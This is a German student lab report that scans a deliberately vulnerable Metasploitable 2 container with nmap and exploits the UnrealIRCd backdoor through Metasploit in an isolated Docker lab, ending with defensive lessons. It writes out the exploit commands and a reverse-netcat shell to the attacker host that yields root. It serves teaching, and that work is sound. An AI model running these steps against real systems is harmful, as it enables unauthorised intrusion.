# Enumeration & Fingerprinting

**Dominik Hausammann** · Modul 182 – Systemsicherheit implementieren · 02.12.2026

In diesem Auftrag habe ich eine kleine Angriffs-Umgebung aufgebaut und ein absichtlich verwundbares System (Metasploitable 2) unter die Lupe genommen. Ziel war es, möglichst viele Informationen über das Zielsystem zu sammeln (Enumeration), daraus Schwachstellen abzuleiten und am Schluss tatsächlich einen Exploit durchzuführen. Alles lief in einer isolierten Lab-Umgebung – das verwundbare System war zu keinem Zeitpunkt aus dem Internet erreichbar.

---

## 1. Lab-Umgebung aufsetzen

Ich habe die Umgebung mit Docker Compose aufgebaut (Variante 2 aus der Vorgabe). Dabei laufen zwei Container im selben, isolierten Netz: mein Angreifer (Kali Linux) und das Ziel (Metasploitable 2).

| Rolle | Container | Hostname | IP |
|---|---|---|---|
| Angreifer | `kalibox` | `attacker` | 172.16.17.3 |
| Ziel | `metasploitable2` | `victim` | 172.16.17.2 |

Das Netz `pentest_network` ist ein eigenes Bridge-Netz mit dem Subnetz `172.16.17.0/24`. Gestartet habe ich alles so:

```bash
docker compose up -d
docker exec -it metasploitable2 /bin/bash   # im Ziel die Dienste starten
/bin/services.sh
docker exec -it kalibox /bin/bash            # danach arbeite ich im Kali-Container
```

<img width="1890" height="834" alt="image" src="https://github.com/user-attachments/assets/52741553-ccd2-44a6-b56a-0b9bf84d74fa" />


### Ziel 1: Kommen Kali und Metasploitable zusammen?

Zuerst wollte ich sehen, ob mein Angreifer das Ziel überhaupt erreicht. Ein Ping hat das bestätigt:

```bash
ping -c 3 metasploitable2
```
```
PING metasploitable2 (172.16.17.2) 56(84) bytes of data.
64 bytes from 172.16.17.2: icmp_seq=1 ttl=64 time=0.220 ms
64 bytes from 172.16.17.2: icmp_seq=2 ttl=64 time=0.062 ms
64 bytes from 172.16.17.2: icmp_seq=3 ttl=64 time=0.145 ms
--- 3 packets transmitted, 3 received, 0% packet loss ---
```

Kein einziges Paket verloren – die beiden reden also sauber miteinander.

<img width="1443" height="249" alt="image" src="https://github.com/user-attachments/assets/22747535-31e9-451b-9743-1370136221b6" />


### Ziel 2: Hängt das Ziel am Internet?

Nein, und das ist Absicht. Das Ziel hängt nur am isolierten Bridge-Netz. Im Compose-File ist einzig `127.0.0.1:80:80` gemappt, also nur von meinem eigenen Rechner erreichbar, nicht von aussen. Ausgehend geht alles über NAT des Docker-Gateways. So kann ich gefahrlos mit einem absichtlich löchrigen System spielen, ohne dass es jemand von aussen erreicht.

---

## 2. Enumeration & Port Scanning

Jetzt der eigentliche spannende Teil: Was läuft auf dem Ziel? Alle Scans habe ich von Kali (172.16.17.3) gegen das Ziel (172.16.17.2) gefahren.

### Erst mal schauen, wer da ist

```bash
nmap -sn 172.16.17.0/24
```

Damit habe ich die Live-Hosts im Lab gefunden – wie erwartet Gateway, Kali und Metasploitable.

<img width="1149" height="309" alt="image" src="https://github.com/user-attachments/assets/f05eeecf-0a27-4569-902b-2576426d939f" />


### Alle Ports absuchen (TCP-SYN-Scan)

```bash
nmap -sS -p- 172.16.17.2
```

Ich habe einen SYN-Scan genutzt. Der gilt als „stealthy", weil er den TCP-Handshake nie ganz abschliesst: Es wird nur ein SYN geschickt, auf das SYN-ACK antwortet der Scanner aber nicht mehr mit dem finalen ACK. Mit `-p-` schaue ich mir alle 65535 Ports an statt nur die üblichen 1000.

<img width="1135" height="820" alt="image" src="https://github.com/user-attachments/assets/a23b24dd-0af1-4c36-b935-e82f84d387df" />


### Welche Dienste in welcher Version? (das Herzstück)

```bash
nmap -sS -sV 172.16.17.2
```

Hier wird's interessant – mit `-sV` bekomme ich zu jedem offenen Port den Dienst samt Version. Das brauche ich nachher, um gezielt nach bekannten Schwachstellen zu suchen. Herausgekommen ist diese Liste:

| Port | Dienst | Version |
|---|---|---|
| 21 | ftp | vsftpd 2.3.4 |
| 22 | ssh | OpenSSH 4.7p1 Debian 8ubuntu1 |
| 23 | telnet | Linux telnetd |
| 25 | smtp | Postfix smtpd |
| 80 | http | Apache httpd 2.2.8 (Ubuntu) DAV/2 |
| 111 | rpcbind | 2 (RPC #100000) |
| 139 / 445 | netbios-ssn | Samba smbd 3.X–4.X (WORKGROUP) |
| 512 / 513 / 514 | exec / login / shell | r-services (rexec, rlogin, rsh) |
| 1099 | java-rmi | GNU Classpath grmiregistry |
| 1524 | ingreslock | Root-Bindshell (Backdoor) |
| 2121 | ftp | ProFTPD 1.3.1 |
| 3306 | mysql | MySQL 5.0.51a-3ubuntu5 |
| 5432 | postgresql | PostgreSQL DB 8.3.0–8.3.7 |
| 5900 | vnc | VNC (Protokoll 3.3) |
| 6000 | X11 | (access denied) |
| 6667 | irc | UnrealIRCd |
| 8009 / 8180 | ajp13 / http | Apache Jserv / Tomcat JSP 1.1 |

Schon beim Überfliegen sieht man: lauter alte Versionen. Ein gefundenes Fressen.

<img width="796" height="489" alt="image" src="https://github.com/user-attachments/assets/9e0c0b69-7467-4d5b-9948-c414bdce590b" />


Eine Sache noch: Die OS-Erkennung (`nmap -O`) habe ich weggelassen bzw. sie ist in der Docker-Variante nicht aussagekräftig, weil sich der Container den Kernel mit dem Host teilt. Für die Dienst-Versionen spielt das keine Rolle.

### Und die UDP-Seite nicht vergessen

Bisher war alles TCP. UDP wird gern vergessen, also habe ich die wichtigsten UDP-Ports auch noch gescannt (ein kompletter UDP-Scan über alle Ports dauert ewig):

```bash
nmap -sU --top-ports 50 172.16.17.2
```

| Port | Dienst |
|---|---|
| 69/udp | tftp (open\|filtered) |
| 111/udp | rpcbind |
| 137/udp | netbios-ns |
| 138/udp | netbios-dgm (open\|filtered) |

<img width="765" height="224" alt="image" src="https://github.com/user-attachments/assets/a5e239a0-89fc-4436-a53f-16c05aa99525" />


---

## 3. Zwei mögliche Exploits recherchieren

Mit der Dienstliste bin ich auf die Suche nach bekannten Schwachstellen gegangen. Zwei haben mir sofort ins Auge gestochen:

**Variante A – vsftpd 2.3.4 Backdoor (CVE-2011-2523).**
Beim FTP-Dienst läuft genau die Version 2.3.4, in die damals eine Hintertür eingeschleust wurde. Gibt man einen Benutzernamen ein, der auf `:)` endet, öffnet der Server eine Root-Shell auf Port 6200. Ziemlich berüchtigt.

**Variante B – UnrealIRCd 3.2.8.1 Backdoor (CVE-2010-2075).**
Der IRC-Server auf Port 6667 ist eine Version, deren Download-Archiv seinerzeit mit bösartigem Code manipuliert war. Eine bestimmte Eingabe führt beliebige Befehle auf dem System aus – perfekt für eine Reverse-Shell. Diesen habe ich für die Durchführung genommen.

---

## 4. Den Exploit durchführen (UnrealIRCd)

Gearbeitet habe ich mit dem Metasploit Framework direkt im Kali-Container:

```
msfconsole -q
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 172.16.17.2
set LHOST 172.16.17.3
set PAYLOAD cmd/unix/reverse_netcat
run
```

Kleiner Stolperstein unterwegs: Mit `reverse_bash` kam keine Session zurück, weil die `/bin/sh` auf dem Ziel (dash) kein `/dev/tcp` kann. Mit `reverse_netcat` hat es dann sofort geklappt:

```
[*] Started reverse TCP handler on 172.16.17.3:4444
[+] 172.16.17.2:6667 - The target appears to be vulnerable. UnrealIRCd detected after registration
[*] 172.16.17.2:6667 - Sending IRC backdoor command
[*] Command shell session 1 opened (172.16.17.3:4444 -> 172.16.17.2:59412)
```

Um zu beweisen, dass ich wirklich drin bin, habe ich kurz ein paar Befehle abgesetzt:

```
id
uid=0(root) gid=0(root) groups=0(root)
whoami
root
hostname
victim
```

Und da ist er – `uid=0(root)`. Ich habe also vollen Root-Zugriff auf dem Zielsystem.

<img width="1057" height="404" alt="image" src="https://github.com/user-attachments/assets/9cc41795-de8c-4f29-ba2c-e48a110092f5" />


Die vsftpd-Backdoor (Variante A) habe ich auch noch ausprobiert. Metasploit erkennt die Schwachstelle am Banner (`220 (vsFTPd 2.3.4)` → „Backdoor has been spawned!"), aber eine stabile Shell kam in der Docker-Variante nicht zustande. Darum ist UnrealIRCd mein „richtiger" Exploit geworden.

---

## 5. Was hätte die Gegenseite besser machen müssen? (Resilienz)

Zum Abschluss habe ich mir überlegt, wie man so einen Angriff verhindert hätte. Drei Punkte, die hier klar gefehlt haben:

1. **Aktuell bleiben und Herkunft prüfen.** Die Backdoor kam überhaupt nur rein, weil eine manipulierte Version im Einsatz war. Software sollte man nur aus vertrauenswürdigen Quellen beziehen, die Prüfsummen/Signaturen kontrollieren und bekannte Lücken schnell patchen. Die Schwachstelle war seit Jahren bekannt und längst behoben.

2. **Nicht alles offen lassen.** Das Ziel fährt gefühlt jeden Dienst, den es gibt (IRC, FTP, Telnet, rsh …). Jeder offene Port ist eine mögliche Tür. Man sollte nur betreiben, was man wirklich braucht, den Rest abschalten und per Firewall nur die nötigen Ports und Quellen zulassen.

3. **Dienste nicht als root und Augen offen halten.** Meine Shell war sofort root, weil der IRC-Dienst als root lief. Hätte er unter einem eingeschränkten Benutzer gelaufen, wäre der Schaden viel kleiner gewesen. Dazu gehört auch Monitoring: Ein IDS/IPS (z. B. Suricata oder Snort) hätte die plötzliche Reverse-Shell auf Port 4444 bemerken und Alarm schlagen können.

---

## 6. Fazit

Der Aufbau hat funktioniert: Kali und Metasploitable finden sich, und das Ziel ist sauber vom Internet abgeschottet. Beim Scannen (TCP und UDP) sind jede Menge veraltete Dienste aufgetaucht. Aus zwei davon habe ich Exploits recherchiert und die UnrealIRCd-Backdoor erfolgreich ausgenutzt – mit Root-Zugriff als Ergebnis. Mit Patchen, weniger offenen Diensten und dem Prinzip der minimalen Rechte plus Monitoring wäre das Ganze gar nicht erst so weit gekommen.

---

## Quellen

- CVE-2011-2523 (vsftpd 2.3.4 Backdoor) – https://nvd.nist.gov/vuln/detail/CVE-2011-2523
- CVE-2010-2075 (UnrealIRCd 3.2.8.1 Backdoor) – https://nvd.nist.gov/vuln/detail/CVE-2010-2075
- Rapid7 – Metasploitable 2 Exploitability Guide – https://docs.rapid7.com/metasploit/metasploitable-2-exploitability-guide
- Nmap Reference Guide – https://nmap.org/book/man.html
